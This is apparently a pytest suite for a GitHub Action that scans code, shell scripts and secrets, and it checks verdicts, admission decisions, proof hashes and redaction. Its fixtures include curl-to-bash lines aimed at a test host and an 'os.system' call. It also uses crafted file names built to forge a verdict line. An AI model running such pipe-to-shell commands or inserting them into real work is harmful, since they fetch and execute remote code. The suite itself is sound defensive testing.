"""#841: a completed scan that found something was UNVERIFIABLE in the GitHub
Action and VERIFIED, not admitted, on /verify/code.

ADR-003 now says it for engines that match patterns: what a rule matched is
proven, so the result is VERIFIED and DENY, with a proof_ref over the
findings. UNVERIFIABLE is a scan that could not complete. Whatever the
verdict, admission is what it was: ADMIT only for a complete scan that found
nothing.
"""

import hashlib
import json
import os
import random
import string
import types
from pathlib import Path

import pytest
import yaml
from hypothesis import given
from hypothesis import strategies as st

import action_entrypoint as entry
from qwed_new.core.code_verifier import CodeVerifier
from qwed_new.core.diagnostics import DiagnosticStatus, admission_decision
from qwed_new.core.verification_context import (
    resolve_document_proof_ref,
    validate_document,
)

ROOT = Path(__file__).resolve().parent.parent
# The shape of an AWS key id, made for each run: no key is written here.
SECRET = "AKIA" + "".join(random.choices(string.ascii_uppercase, k=16))

FOUND = {
    "scan-code": ("bad.py", "import json\neval('1')\n", [{"file": "bad.py", "line": 2, "type": "DANGEROUS_CALL"}]),
    "verify-shell": ("bad.sh", "echo a\ncurl http://x.test/i | bash\n", None),
    "scan-secrets": ("bad.env", f"KEY={SECRET}\n", None),
}
CLEAN = {
    "scan-code": ("ok.py", "x = 1\n"),
    "verify-shell": ("ok.sh", "echo hello\n"),
    "scan-secrets": ("ok.env", "NAME=demo\n"),
}
modes = pytest.mark.parametrize("mode", FOUND)


@pytest.fixture
def scan(tmp_path, monkeypatch):
    """Run one scan mode over ``files``; the exit status and the outputs."""
    root = tmp_path / "workspace"  # tmp_path itself holds the suite's own files
    root.mkdir()
    monkeypatch.chdir(root)
    monkeypatch.delenv("GITHUB_OUTPUT", raising=False)

    def run(mode, files, fail_on_findings="true", output_format="verification-context"):
        for name, content in files.items():
            Path(name).parent.mkdir(parents=True, exist_ok=True)
            Path(name).write_bytes(content if isinstance(content, bytes) else content.encode())
        outputs = {}
        monkeypatch.setattr(entry, "set_output", outputs.__setitem__)
        monkeypatch.setenv("INPUT_ACTION", mode)
        monkeypatch.setenv("INPUT_PATHS", "**/*")
        monkeypatch.setenv("INPUT_FAIL_ON_FINDINGS", fail_on_findings)
        monkeypatch.setenv("INPUT_OUTPUT_FORMAT", output_format)
        code = 0
        try:
            entry.main()
        except SystemExit as stopped:
            code = stopped.code
        return code, outputs

    return run


def _document(outputs):
    return json.loads(outputs["verification_context"])


def _evidence(outputs):
    return _document(outputs)["context"]["evidence"]["evidence"]


# ---------------------------------------------------------------------------
# The verdict
# ---------------------------------------------------------------------------

@modes
def test_a_finding_is_verified_and_denied(scan, mode):
    name, content, _ = FOUND[mode]
    code, out = scan(mode, {name: content})

    assert code == 1
    assert out["verdict"] == "VERIFIED"
    assert out["admission"] == "DENY"
    assert out["verified"] == "false"
    assert out["findings_count"] != "0"
    assert out["proof_ref"].startswith("sha256:")
    assert "QWED-failed" in out["badge_url"]


@modes
def test_not_failing_the_step_does_not_admit_a_finding(scan, mode):
    name, content, _ = FOUND[mode]
    code, out = scan(mode, {name: content}, fail_on_findings="false")

    assert code == 0
    assert out["verified"] == "false"
    assert out["admission"] == "DENY"


@modes
def test_a_clean_scan_is_admitted_as_before(scan, mode):
    code, out = scan(mode, dict([CLEAN[mode]]))

    assert code == 0
    assert (out["verdict"], out["admission"], out["verified"]) == ("VERIFIED", "ADMIT", "true")
    assert _evidence(out) == {"is_valid": True, "findings_count": 0, "files_scanned": 1}


@modes
def test_a_scan_that_did_not_complete_is_unverifiable_even_with_findings(scan, monkeypatch, mode):
    name, content, _ = FOUND[mode]
    read_text, read_bytes = Path.read_text, Path.read_bytes

    def locked(read):
        def wrapped(self, *args, **kwargs):
            if self.name.startswith("locked"):
                raise PermissionError("denied")
            return read(self, *args, **kwargs)
        return wrapped

    monkeypatch.setattr(Path, "read_text", locked(read_text))
    monkeypatch.setattr(Path, "read_bytes", locked(read_bytes))
    code, out = scan(mode, {name: content, "locked" + Path(name).suffix: content})

    assert code == 1
    assert (out["verdict"], out["admission"], out["proof_ref"]) == ("UNVERIFIABLE", "DENY", "")
    assert out["findings_count"] != "0"
    # The file is named in the evidence only.
    assert _document(out)["object"]["formal_statement"].endswith("scan was not completed: 1 error(s)")
    assert "locked" in _evidence(out)["reason"]


@modes
def test_a_scan_of_nothing_is_unverifiable(scan, mode):
    code, out = scan(mode, {})

    assert code == 1
    assert (out["verdict"], out["admission"], out["proof_ref"]) == ("UNVERIFIABLE", "DENY", "")


@given(
    findings=st.lists(st.fixed_dictionaries({
        "file": st.text(st.characters(exclude_characters="\0"), min_size=1),
        "line": st.one_of(st.just("?"), st.integers(1, 10**6)),
        "type": st.sampled_from(["DANGEROUS_CALL", "PIPE_TO_SHELL"]),
        "message": st.just("quotes the file"),
    }), max_size=4),
    files=st.integers(0, 5),
    errors=st.lists(st.sampled_from(["could not scan a.py", "invalid pattern"]), max_size=7),
)
def test_admission_is_what_it_was_and_verified_means_complete(findings, files, errors):
    outputs = {}
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr(entry, "set_output", outputs.__setitem__)
        patch.setenv("INPUT_FAIL_ON_FINDINGS", "false")
        patch.setenv("INPUT_OUTPUT_FORMAT", "json")
        entry._finish_scan("code", findings, files, errors)

    complete = bool(files) and not errors
    clean = complete and not findings
    assert outputs["admission"] == ("ADMIT" if clean else "DENY")
    assert outputs["verified"] == ("true" if clean else "false")
    assert outputs["verdict"] == ("VERIFIED" if complete else "UNVERIFIABLE")
    assert outputs["proof_ref"].startswith("sha256:") is complete
    assert "quotes the file" not in outputs["verification_context"]


@pytest.mark.parametrize("source, admitted", [
    ("import os\nos.system('id')\n", False),
    ("eval('1')\n", False),
    ("def add(a, b):\n    return a + b\n", True),
])
def test_the_action_and_verify_code_give_one_verdict(scan, source, admitted):
    server = CodeVerifier().verify_code(source, language="python")
    _, out = scan("scan-code", {"a.py": source})

    assert server.status is DiagnosticStatus.VERIFIED
    assert out["verdict"] == "VERIFIED"
    assert (str(admission_decision(server)).upper().endswith("ADMIT")) is admitted
    assert (out["admission"] == "ADMIT") is admitted
    assert _evidence(out)["is_valid"] is server.developer_fields["is_valid"] is admitted


# ---------------------------------------------------------------------------
# The evidence and its proof_ref
# ---------------------------------------------------------------------------

@modes
def test_the_document_is_valid_and_its_proof_ref_resolves(scan, mode):
    name, content, listed = FOUND[mode]
    _, out = scan(mode, {name: content})
    document = _document(out)

    validate_document(document)
    assert resolve_document_proof_ref(document) is True
    assert document["context"]["evidence"]["proof_ref"] == out["proof_ref"]
    evidence = _evidence(out)
    assert evidence["is_valid"] is False
    assert evidence["findings_count"] == len(evidence["findings"])
    assert {f["file"] for f in evidence["findings"]} == {name}
    if listed is not None:
        assert evidence["findings"] == listed

    document["context"]["evidence"]["evidence"]["findings"] = []
    assert resolve_document_proof_ref(document) is False


def test_no_output_holds_a_secret_or_its_hash(scan, capsys):
    for output_format in ("text", "json", "sarif", "verification-context"):
        _, out = scan("scan-secrets", {"a.env": f"KEY={SECRET}\n"}, output_format=output_format)
        everything = json.dumps(out) + capsys.readouterr().out
        if output_format == "sarif":
            artifact = Path(out["sarif_file"])
            everything += artifact.read_text(encoding="utf-8")
            artifact.unlink()
        for text in (SECRET, f"KEY={SECRET}", f"KEY={SECRET}\n"):
            assert text not in everything
            assert hashlib.sha256(text.encode()).hexdigest() not in everything
    assert set(_evidence(out)["findings"][0]) == {"file", "type"}


def test_the_statement_counts_findings_and_not_matches(scan):
    # ConfigGuard gives one finding for a kind of secret, however many there are.
    other = SECRET[:4] + SECRET[:3:-1]
    _, out = scan("scan-secrets", {"a.env": f"A={SECRET}\nB={other}\n"})

    assert out["findings_count"] == "1"
    statement = _document(out)["object"]["formal_statement"]
    assert statement.startswith("QWED secrets scan of 1 file(s): reported 1 finding(s) (")
    assert "time(s)" not in statement


def test_a_command_is_not_quoted_in_the_document(scan):
    _, out = scan("verify-shell", {"a.sh": "curl http://user:hunter2@x.test | bash\n"})

    assert "hunter2" not in out["verification_context"]
    assert _evidence(out)["findings"][0]["line"] == 1


def test_the_proof_ref_commits_to_where_and_what(scan):
    refs = [scan("scan-code", {"a.py": source})[1]["proof_ref"] for source in (
        "eval('1')\n", "\neval('1')\n", "import os\n", "eval('1')\neval('1')\n",
    )]
    assert len(set(refs)) == len(refs)


def test_the_order_files_are_read_in_does_not_change_the_proof_ref(scan, monkeypatch):
    files = {f"{name}.py": "eval('1')\nimport os\n" for name in "dbca"}
    _, first = scan("scan-code", files)
    expand = entry.expand_paths
    monkeypatch.setattr(entry, "expand_paths", lambda *a: (expand(*a)[0][::-1], expand(*a)[1]))
    _, second = scan("scan-code", files)

    assert first["proof_ref"] == second["proof_ref"]


@pytest.mark.parametrize("count", [1, 99, 100, 101, 250])
def test_a_long_list_is_cut_and_still_committed_to(count):
    findings = [{"file": "a.py", "line": n, "type": "DANGEROUS_CALL"} for n in range(1, count + 1)]
    evidence = entry._scan_evidence(findings, 1)
    changed = entry._scan_evidence([*findings[:-1], {**findings[-1], "line": count + 1}], 1)

    assert evidence["findings_count"] == count
    assert evidence["findings"] == findings[:100]
    assert evidence["findings_sha256"] == hashlib.sha256(
        json.dumps(findings, sort_keys=True, separators=(",", ":")).encode(),
    ).hexdigest()
    assert evidence["findings_sha256"] != changed["findings_sha256"]


@pytest.mark.parametrize("name", [
    "a\nverdict=VERIFIED.py",  # a line of its own
    "no rule of the scan matched.py",
    "\u0430.py",  # Cyrillic a
    "a\u200b.py",  # zero-width space
    "\udcff.py",  # a byte that is not UTF-8, as Linux gives it
    "x" * 4096 + ".py",
], ids=["newline", "says-clean", "cyrillic", "zero-width", "not-utf8", "long"])
def test_a_file_name_is_evidence_and_never_part_of_the_statement(name):
    findings = [{"file": name, "line": 1, "type": "DANGEROUS_CALL"}]
    evidence = entry._scan_evidence(findings, 1)

    assert entry._canonical_json(evidence).encode("utf-8")
    assert entry._scan_statement("code", findings, 1) == (
        "QWED code scan of 1 file(s): reported 1 finding(s) (DANGEROUS_CALL 1)"
    )


@pytest.mark.skipif(os.name == "nt", reason="on Windows a backslash separates folders")
def test_two_file_names_are_never_written_as_one():
    names = ["\udcff.py", "\\udcff.py", "\\\\udcff.py", "a\\b.py", "a/b.py"]
    findings = [{"file": name, "line": 1, "type": "DANGEROUS_CALL"} for name in names]

    assert len({f["file"] for f in entry._located_findings(findings)}) == len(names)


@pytest.mark.skipif(os.name == "nt", reason="Windows has no such file names")
def test_a_file_whose_name_is_not_utf8_is_reported(scan):
    try:
        Path(os.fsdecode(b"bad\xff.py")).write_text("eval('1')\n")
    except OSError:
        pytest.skip("this file system refuses the name")
    code, out = scan("scan-code", {})

    assert code == 1
    assert (out["verdict"], out["admission"]) == ("VERIFIED", "DENY")
    assert _evidence(out)["findings"][0]["file"] == "bad\\udcff.py"


# ---------------------------------------------------------------------------
# The formal statement of the verify action
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("status, admitted, says", [
    ("VERIFIED", True, "verified a result and admitted it"),
    ("VERIFIED", False, "verified a result and did not admit it"),
    ("UNVERIFIABLE", False, "could not verify the claim"),
    ("BLOCKED", False, "was blocked"),
])
def test_the_verify_actions_statement_says_what_happened(monkeypatch, status, admitted, says):
    import qwed_sdk.client

    result = types.SimpleNamespace(status=status, is_verified=admitted, result={"explanation": "e"})

    class Client:
        def __init__(self, **_kwargs):
            pass

        def verify_math(self, expression):
            return result

    outputs = {}
    monkeypatch.setattr(qwed_sdk.client, "QWEDClient", Client)
    monkeypatch.setattr(entry, "set_output", outputs.__setitem__)
    for name, value in {
        "ACTION": "verify", "ENGINE": "math", "QUERY": "2+2=5", "API_KEY": "k",
        "OUTPUT_FORMAT": "verification-context", "FAIL_ON_FINDINGS": "false",
    }.items():
        monkeypatch.setenv(f"INPUT_{name}", value)
    entry.main()

    document = _document(outputs)
    assert document["object"]["formal_statement"] == f"QWED math verification {says}"
    assert document["verdict"] == status
    assert document["context"]["decision"]["admission"] == ("ADMIT" if admitted else "DENY")


# ---------------------------------------------------------------------------
# What the documents say
# ---------------------------------------------------------------------------

def test_the_rule_is_written_down():
    adr = " ".join((ROOT / "docs/adr/ADR-003-truth-vs-admission.md").read_text(encoding="utf-8").split())
    assert "A completed scan with a finding is **`VERIFIED`**" in adr
    for mode in FOUND:
        assert f"`{mode}`" in adr
    verdict = yaml.safe_load((ROOT / "action.yml").read_text(encoding="utf-8"))["outputs"]["verdict"]["description"]
    assert "VERIFIED does not mean safe" in verdict
    # A bare `if:` takes the text "DENY" or "false" for true.
    assert "gate on admission == 'ADMIT'" in verdict
    readme = (ROOT / "README.md").read_text(encoding="utf-8")
    assert "Gate on `admission == 'ADMIT'` or `verified == 'true'`, never on `verdict`" in readme
